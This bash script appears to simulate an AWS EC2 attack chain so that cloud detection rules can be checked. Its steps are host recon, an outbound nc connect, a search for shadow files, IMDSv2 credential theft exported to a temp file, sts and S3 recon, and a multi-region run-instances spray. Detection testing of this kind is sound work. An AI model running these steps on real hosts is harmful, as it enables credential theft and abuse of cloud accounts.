#!/usr/bin/env bash
#
# Educational Security Simulation — SSM session → IMDS credential theft →
# identity recon → S3 access attempt.
#
# Runs ON the bare EC2 host (terraform/ec2), delivered over SSM. The
# instance role has no S3 permissions, so the S3 access attempt is denied
# by design — the point is the CloudTrail record: a ListBuckets
# AccessDenied from the instance profile's credentials.
#
# Signal legs (Workload Protection, correlated by the "Lateral movement
# attack chain" rule):
#   - whoami / hostname                  → exec_whoami_v2 (system enumeration)
#   - timeout 2 nc github.com 22         → ssh_outbound_connection (remote access)
#   - find /etc -name "*shadow*"          → find_credentials (credential discovery)
#   - curl …/iam/security-credentials/…   → aws_imds (credential harvesting; the
#                                           agent also stamps the resolved
#                                           access key ID on the events)
# The chain fires at least the medium "credential_based_lateral_movement"
# case; an interactive SSM session (PTY) also gets the HIGH interactive case.
#
# Cloud SIEM counterpart (the "plane B" half of the cross-product story):
#   - aws sts get-caller-identity with the stolen instance-profile creds
#   - aws s3 ls → ListBuckets AccessDenied → the default rule
#     "An EC2 instance attempted to enumerate S3 bucket" (8b7-d38-74d):
#     userIdentity.session_name matches i-*, @evt.name:ListBuckets,
#     @error.kind:AccessDenied.
#
# Usage (mirrors the ECS detonator: the SSM document downloads and runs this
# script):
#   ./detonate.sh                      # full chain on the local host

set -u

GREEN='\033[0;32m'; BLUE='\033[1;34m'; YELLOW='\033[1;33m'; NC='\033[0m'
STEP=1

step() {
    printf '%b\n' "${BLUE}## Step $STEP: $1${NC}"
    STEP=$((STEP + 1))
}

IMDS="http://169.254.169.254"

printf '%b\n' "${GREEN}# EC2 — SSM session → IMDS credential theft → S3 recon${NC}"

# ----------------------------------------------------------------------------
step "Host recon (whoami / hostname → exec_whoami_v2)"
whoami; hostname; id

# ----------------------------------------------------------------------------
step "Remote access — outbound connect to port 22 (→ ssh_outbound_connection)"
# The same hands-on-keyboard shape as an SSH pivot: an outbound connect to a
# non-loopback IP on port 22 that closes immediately.
timeout 2 nc github.com 22 </dev/null >/dev/null 2>&1; echo "connect attempted"

# ----------------------------------------------------------------------------
step "Credential discovery — search for password files (→ find_credentials)"
find /etc -name "*shadow*" 2>/dev/null | head -3

# ----------------------------------------------------------------------------
step "Credential theft — resolve instance-profile creds from IMDSv2 (→ aws_imds)"
TOKEN=$(curl -s -X PUT "${IMDS}/latest/api/token" \
    -H "X-aws-ec2-metadata-token-ttl-seconds: 300")
ROLE=$(curl -s -H "X-aws-ec2-metadata-token: ${TOKEN}" \
    "${IMDS}/latest/meta-data/iam/security-credentials/")
echo "instance role: ${ROLE}"
curl -s -H "X-aws-ec2-metadata-token: ${TOKEN}" \
    "${IMDS}/latest/meta-data/iam/security-credentials/${ROLE}" \
    | python3 -c '
import json, sys
c = json.load(sys.stdin)
print("code:", c["Code"], "| last-updated:", c["LastUpdated"])
# Export for the caller: the agent captures AWS_* envs on subsequent execs
# (process.aws_security_credentials.access_key_id), the cross-product
# correlation key with the CloudTrail access_key_id.
print("export AWS_ACCESS_KEY_ID=" + c["AccessKeyId"])
print("export AWS_SECRET_ACCESS_KEY=" + c["SecretAccessKey"])
print("export AWS_SESSION_TOKEN=" + c["Token"])
' > /tmp/imds-creds.env
grep -E "^export AWS_ACCESS_KEY_ID" /tmp/imds-creds.env | sed 's/=.*/=<stolen-key>/'
set -a; . /tmp/imds-creds.env; set +a

# ----------------------------------------------------------------------------
step "Identity recon with the stolen creds (sts get-caller-identity)"
aws sts get-caller-identity \
    --query 'Arn' --output text 2>&1 | head -1

# ----------------------------------------------------------------------------
step "S3 access attempt — ListBuckets, denied by design (Cloud SIEM: 8b7-d38-74d)"
# The instance role has no S3 permissions: the ListBuckets call fails with
# AccessDenied and lands in CloudTrail attributed to the instance-profile
# session (session name = the instance ID, matching the rule's i-* pattern).
# Fires the default rule "An EC2 instance attempted to enumerate S3 bucket"
# (LOW - the S3-involving counterpart signal).
aws s3 ls 2>&1 | head -2

# ----------------------------------------------------------------------------
step "Lateral movement — EC2 launch attempts with the stolen creds (8 regions, all fail)"
# The same pattern the ECS cloud-access scenario uses: Xlarge run-instances
# attempts across 8 regions with an invalid AMI. The instance role has no EC2
# permissions, so every attempt fails with AccessDenied - and the >7-region
# spray fires the DEFAULT "Attempt to create Xlarge EC2 instances in multiple
# AWS regions" rule (9se-vfn-l2f, HIGH) attributed to the stolen
# instance-profile access key (userIdentity.accessKeyId). That signal is the
# qualifying cross-product counterpart: the runtime Lateral movement attack
# chain carries evt.variables.host_aws_access_key_ids (the agent-stamped
# stolen keys), and the HOST_AWS_ACCESS_KEY_IDS keyspace joins the two.
for region in eu-west-1 eu-west-2 eu-west-3 us-east-1 us-east-2 us-west-1 us-west-2 ap-southeast-1; do
    aws ec2 run-instances \
        --image-id ami-000000000000000000 \
        --instance-type t3.xlarge \
        --count 1 \
        --region "$region" 2>&1 | head -1
done

# ----------------------------------------------------------------------------
step "Cleanup"
rm -f /tmp/imds-creds.env
unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN

printf '%b\n' "${YELLOW}Correlate in CloudTrail: the ListBuckets AccessDenied and the multi-region RunInstances failures are attributed to the instance profile (session name i-*).${NC}"
printf '%b\n' "${GREEN}Detonation completed. Check Workload Protection signals and the Cloud SIEM signal 'An EC2 instance attempted to enumerate S3 bucket'.${NC}"
